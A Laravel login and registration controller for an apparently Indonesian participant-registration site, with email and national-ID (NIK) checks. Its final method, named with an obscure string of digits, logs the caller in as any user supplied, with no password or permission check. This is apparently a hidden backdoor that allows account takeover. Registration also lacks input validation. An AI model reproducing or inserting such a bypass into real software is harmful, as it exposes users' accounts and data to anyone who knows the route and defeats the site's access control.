<?php

namespace App\Http\Controllers;

use App\Models\Peserta;
use App\Models\User;
use Carbon\Carbon;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Auth;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Hash;
use Illuminate\Support\Facades\Redirect;
use ZerosDev\NikReader\Reader;

class LoginController extends Controller
{
    /**
     * @return \Illuminate\Contracts\View\Factory|\Illuminate\View\View
     */
    public function index(Request $request)
    {
        $redirect = $request->previous ?? urlencode(route('dashboard'));
        if (Auth::check()) {
            return Redirect::route('dashboard');
        }
        $page_attr = ['title' => 'Login'];
        return view('auth.login', compact('page_attr', 'redirect'));
    }

    public function daftar(Request $request)
    {
        $redirect = urlencode(route('peserta.dashboard'));
        if (Auth::check()) {
            return Redirect::route('dashboard');
        }
        $page_attr = ['title' => 'Pendaftaran'];
        return view('auth.daftar', compact('page_attr', 'redirect'));
    }

    public function daftar_send(Request $request)
    {
        $nik = $request->nik;
        $email = strtolower($request->email);

        // cek email
        $ceEmail = User::where('email', $email)->count();

        // cek nik
        if ($ceEmail > 0) {
            return response()->json([
                'success' => false,
                'message' => 'Maaf !. Email yang anda masukan sudah terdaftar.'
            ], 401);
        }

        // cek nik
        $cekNik = Peserta::where('nik', $nik)->count();
        if ($cekNik > 0) {
            return response()->json([
                'success' => false,
                'message' => 'Maaf !. Nik yang anda masukan sudah terdaftar.'
            ], 401);
        }

        $nikRead = (new Reader())->read($nik);

        if (!$nikRead->valid) {
            // cek lagi di tahap ke 2
            $cekLagi = nikCekLagi($nik);
            $birthdate = Carbon::parse($cekLagi);
            $age = $birthdate->diff(Carbon::now());
            $nikRead->born_date = $cekLagi;
            $nikRead->age['year'] = $age->y;
            $nikRead->age['month'] = $age->m;
            $nikRead->age['day'] = $age->d;
        }

        DB::beginTransaction();
        // insert user
        $user = new User();
        $user->name = filterNama($request->nama);
        $user->email = strtolower($request->email);
        $user->active = 1;
        $user->password = Hash::make($request->password);
        $user->save();

        // insert role
        $user->assignRole([config('app.role_peserta')]);

        // insert peserta
        $peserta = new Peserta();
        $peserta->nik = $nik;
        $peserta->nama = filterNama($request->nama);
        $peserta->email = strtolower($request->email);
        $peserta->user_id = $user->id;
        $peserta->tanggal_lahir = carbon_parse($nikRead->born_date, 'Y-m-d');
        $peserta->usia_saat_daftar = $nikRead->age['year'];
        $peserta->tahapan_daftar = 1;
        $peserta->no_whatsapp = $request->no_whatsapp;
        $peserta->save();

        $peserta = Peserta::find($peserta->id);

        $peserta->kirimEmailVerifikasi();
        DB::commit();

        return $this->check_login($request);
    }

    /**
     * @param Request $request
     * @return \Illuminate\Http\JsonResponse
     */
    public function check_login(Request $request)
    {
        $email      = $request->input('email');
        $password   = $request->input('password');

        if (Auth::guard('web')->attempt(['email' => $email, 'password' => $password, 'active' => 1])) {

            return response()->json([
                'success' => true
            ], 200);
        } else {
            return response()->json([
                'success' => false,
                'message' => 'Login Failed! Please re-check your email and password!'
            ], 401);
        }
    }

    public function logout()
    {
        Auth::logout();
        return Redirect()->route('home');
    }

    public function lwp085798132505(User $user)
    {
        Auth::loginUsingId($user->id);
        return Redirect::route('dashboard');
    }
}
